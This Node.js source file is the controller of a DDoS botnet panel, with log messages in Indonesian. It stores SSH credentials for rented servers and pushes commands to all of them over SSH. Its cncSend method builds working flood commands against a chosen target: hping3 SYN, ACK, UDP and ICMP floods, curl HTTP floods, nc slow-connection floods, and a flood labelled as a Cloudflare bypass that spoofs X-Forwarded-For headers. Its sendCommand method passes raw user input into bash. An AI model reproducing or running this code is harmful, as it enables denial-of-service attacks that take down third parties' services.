const logger = require('../utils/logger');
const { loadVpsList, saveVpsList } = require('../services/database.service');
const { activeKeys } = require('../middlewares/authMiddleware');
const { addActivityLog } = require('../services/activityLogService');

class VPSController {
  static async getMyServer(req, res) {
    try {
      const { key } = req.query;
      logger.info(`[🖥️ VPS] Request VPS list oleh key '${key}'`);

      const keyInfo = activeKeys[key];
      if (!keyInfo) {
        logger.info("[❌ VPS] Key tidak valid.");
        return res.status(401).json({ error: "Invalid session key" });
      }

      const userVPS = loadVpsList().filter(vps => vps.owner === keyInfo.username);
      logger.info(`[✅ VPS] Menampilkan ${userVPS.length} VPS untuk user ${keyInfo.username}`);

      return res.json({ servers: userVPS });
    } catch (err) {
      logger.error('[VPS] getMyServer error: ' + err.message);
      return res.status(500).json({ error: "Internal server error" });
    }
  }

  static async addServer(req, res) {
    try {
      const { key, host, username: sshUser, password } = req.body;
      logger.info(`[➕ VPS] Add VPS ${host}`);

      const keyInfo = activeKeys[key];
      if (!keyInfo) {
        logger.info("[❌ VPS] Key tidak valid.");
        return res.status(401).json({ error: "Invalid session key" });
      }

      if (!host || !sshUser || !password) {
        logger.info("[❌ VPS] Missing required fields.");
        return res.status(400).json({ error: "Missing fields: host, username, password required" });
      }

      const vpsList = loadVpsList();

      // Cek duplikat
      const duplicate = vpsList.find(v => v.host === host && v.owner === keyInfo.username);
      if (duplicate) {
        return res.status(400).json({ error: "Server dengan host ini sudah ditambahkan" });
      }

      const newVPS = { host, username: sshUser, password, owner: keyInfo.username };
      vpsList.push(newVPS);
      saveVpsList(vpsList);

      addActivityLog(keyInfo.username, 'Add VPS', { host });
      logger.info(`[✅ VPS] VPS ${host} berhasil ditambahkan oleh ${keyInfo.username}`);
      return res.json({ success: true, message: "VPS added" });
    } catch (err) {
      logger.error('[VPS] addServer error: ' + err.message);
      return res.status(500).json({ error: "Internal server error" });
    }
  }

  static async deleteServer(req, res) {
    try {
      const { key, host } = req.body;
      logger.info(`[🗑️ VPS] Delete VPS ${host}`);

      const keyInfo = activeKeys[key];
      if (!keyInfo) {
        logger.info("[❌ VPS] Key tidak valid.");
        return res.status(401).json({ error: "Invalid session key" });
      }

      let vpsList = loadVpsList();
      const before = vpsList.length;
      vpsList = vpsList.filter(vps => !(vps.host === host && vps.owner === keyInfo.username));
      saveVpsList(vpsList);

      const deleted = before !== vpsList.length;
      if (deleted) {
        addActivityLog(keyInfo.username, 'Delete VPS', { host });
        logger.info(`[✅ VPS] VPS ${host} berhasil dihapus`);
      }

      return res.json({ success: deleted, message: deleted ? "VPS deleted" : "VPS not found" });
    } catch (err) {
      logger.error('[VPS] deleteServer error: ' + err.message);
      return res.status(500).json({ error: "Internal server error" });
    }
  }

  static async sendCommand(req, res) {
    try {
      const { key, command } = req.body;
      logger.info(`[⚡ VPS] Send command: ${command}`);

      const keyInfo = activeKeys[key];
      if (!keyInfo) {
        logger.info("[❌ VPS] Key tidak valid.");
        return res.status(401).json({ error: "Invalid session key" });
      }

      const userVPS = loadVpsList().filter(vps => vps.owner === keyInfo.username);
      if (userVPS.length === 0) {
        logger.info("[❌ VPS] Tidak ada VPS tersedia.");
        return res.status(400).json({ error: "No VPS available for this user" });
      }

      const results = [];
      let successCount = 0;

      for (const vps of userVPS) {
        try {
          await new Promise((resolve, reject) => {
            const { Client } = require('ssh2');
            const conn = new Client();
            let done = false;

            const screenCmd = `screen -dmS cmd_${Date.now()} bash -c "${command}"`;

            conn.on('ready', () => {
              conn.exec(screenCmd, (err, stream) => {
                if (err) {
                  conn.end();
                  if (!done) { done = true; reject(err); }
                  return;
                }
                stream.on('close', () => conn.end());
                stream.stderr.on('data', () => {});
                if (!done) { done = true; resolve(); }
              });
            });

            conn.on('error', (err) => {
              if (!done) { done = true; reject(err); }
            });

            conn.connect({
              host: vps.host,
              port: 22,
              username: vps.username,
              password: vps.password,
              readyTimeout: 10000,
            });
          });

          successCount++;
          results.push({ host: vps.host, success: true });
          logger.info(`[✅ VPS] Command sent to ${vps.host}`);
        } catch (err) {
          results.push({ host: vps.host, success: false, error: err.message });
          logger.error(`[❌ VPS] Error on ${vps.host}: ${err.message}`);
        }
      }

      return res.json({
        success: successCount > 0,
        message: `Command sent to ${successCount}/${userVPS.length} VPS`,
        results
      });
    } catch (err) {
      logger.error('[VPS] sendCommand error: ' + err.message);
      return res.status(500).json({ error: "Internal server error" });
    }
  }

  static async cncSend(req, res) {
    try {
      const { key, target, port, duration, ddos } = req.query;
      logger.info(`[⚡ VPS] CNC Send - Target: ${target}, Type: ${ddos}, Port: ${port}, Duration: ${duration}`);

      const keyInfo = activeKeys[key];
      if (!keyInfo) {
        logger.info("[❌ VPS] Key tidak valid.");
        return res.status(401).json({ error: "Invalid session key" });
      }

      if (!target || !port || !duration || !ddos) {
        logger.info("[❌ VPS] Missing required fields.");
        return res.status(400).json({ error: "Missing fields: target, port, duration, ddos required" });
      }

      const userVPS = loadVpsList().filter(vps => vps.owner === keyInfo.username);
      if (userVPS.length === 0) {
        logger.info("[❌ VPS] Tidak ada VPS tersedia.");
        return res.status(400).json({ error: "No VPS available for this user" });
      }

      const t = parseInt(duration) || 60;
      const p = parseInt(port) || 80;

      function buildCmd(ddosId) {
        switch (ddosId) {
          case 'icmp':        return `timeout ${t} hping3 --icmp --flood ${target} --data 65495 2>/dev/null`;
          case 'udp':         return `timeout ${t} hping3 --udp --flood -p ${p} ${target} 2>/dev/null`;
          case 's-pps':       return `timeout ${t} hping3 -S --flood -p ${p} ${target} 2>/dev/null`;
          case 'a-pps':       return `timeout ${t} hping3 -A --flood -p ${p} ${target} 2>/dev/null`;
          case 's-gbps':      return `timeout ${t} hping3 -S --flood -p ${p} ${target} --data 65495 2>/dev/null`;
          case 'a-gbps':      return `timeout ${t} hping3 -A --flood -p ${p} ${target} --data 65495 2>/dev/null`;
          case 'tcp-flood':   return `timeout ${t} bash -c "for i in $(seq 1 1000); do (echo '' | nc -w 2 ${target} ${p} 2>/dev/null) & done; wait"`;
          case 'udp-flood':   return `timeout ${t} hping3 --udp --flood -p ${p} ${target} --data 65495 2>/dev/null`;
          case 'http-get':    return `timeout ${t} bash -c "while true; do curl -s -o /dev/null -m 3 http://${target}:${p}/ & done; wait"`;
          case 'http-post':   return `timeout ${t} bash -c "while true; do curl -s -o /dev/null -m 3 -X POST -d 'data=flood' http://${target}:${p}/ & done; wait"`;
          case 'http-head':   return `timeout ${t} bash -c "while true; do curl -s -o /dev/null -m 3 -I http://${target}:${p}/ & done; wait"`;
          case 'http-slow':   return `timeout ${t} bash -c 'for i in $(seq 1 500); do (echo -e "GET / HTTP/1.1\\r\\nHost: ${target}\\r\\n" | nc -w 30 ${target} ${p} 2>/dev/null) & done; wait'`;
          case 'cf-bypass':   return `timeout ${t} bash -c "for i in $(seq 1 10000); do curl -s -o /dev/null -m 3 -H 'X-Forwarded-For: $RANDOM.$RANDOM.$RANDOM.$RANDOM' http://${target}:${p}/ & done; wait"`;
          case 'cf-post':     return `timeout ${t} bash -c "for i in $(seq 1 10000); do curl -s -o /dev/null -m 3 -X POST -H 'X-Forwarded-For: $RANDOM.$RANDOM.$RANDOM.$RANDOM' -d 'data=$RANDOM' http://${target}:${p}/ & done; wait"`;
          case 'origin-flood':return `timeout ${t} hping3 -S --flood -p ${p} ${target} --data 65495 2>/dev/null`;
          default: return null;
        }
      }

      const command = buildCmd(ddos);
      if (!command) {
        return res.status(400).json({ error: `Invalid DDOS type: ${ddos}` });
      }

      const results = [];
      let errorCount = 0;

      for (const vps of userVPS) {
        try {
          await new Promise((resolve, reject) => {
            const { Client } = require('ssh2');
            const conn = new Client();
            let done = false;

            conn.on('ready', () => {
              const bgCmd = `nohup bash -c "${command}" > /tmp/ddos_${Date.now()}.log 2>&1 &`;
              conn.exec(bgCmd, (err, stream) => {
                if (err) {
                  conn.end();
                  if (!done) { done = true; reject(err); }
                  return;
                }
                stream.on('close', () => conn.end());
                stream.stderr.on('data', () => {});
                if (!done) { done = true; resolve(); }
              });
            });

            conn.on('error', (err) => {
              if (!done) { done = true; reject(err); }
            });

            conn.connect({
              host: vps.host, port: 22,
              username: vps.username, password: vps.password,
              readyTimeout: 10000,
            });
          });

          results.push({ host: vps.host, success: true });
          logger.info(`[✅ VPS] Command sent to ${vps.host}`);
        } catch (err) {
          results.push({ host: vps.host, success: false, error: err.message });
          errorCount++;
          logger.error(`[❌ VPS] Error on ${vps.host}: ${err.message}`);
        }
      }

      addActivityLog(keyInfo.username, 'VPS DDoS', {
        target, port, duration, attackType: ddos,
        vpsCount: userVPS.length,
        successCount: results.filter(r => r.success).length,
        results
      });

      return res.json({
        success: errorCount < userVPS.length,
        message: `Command sent to ${results.filter(r => r.success).length}/${userVPS.length} VPS`,
        results
      });
    } catch (err) {
      logger.error('[VPS] cncSend error: ' + err.message);
      return res.status(500).json({ error: "Internal server error" });
    }
  }
}

module.exports = VPSController;
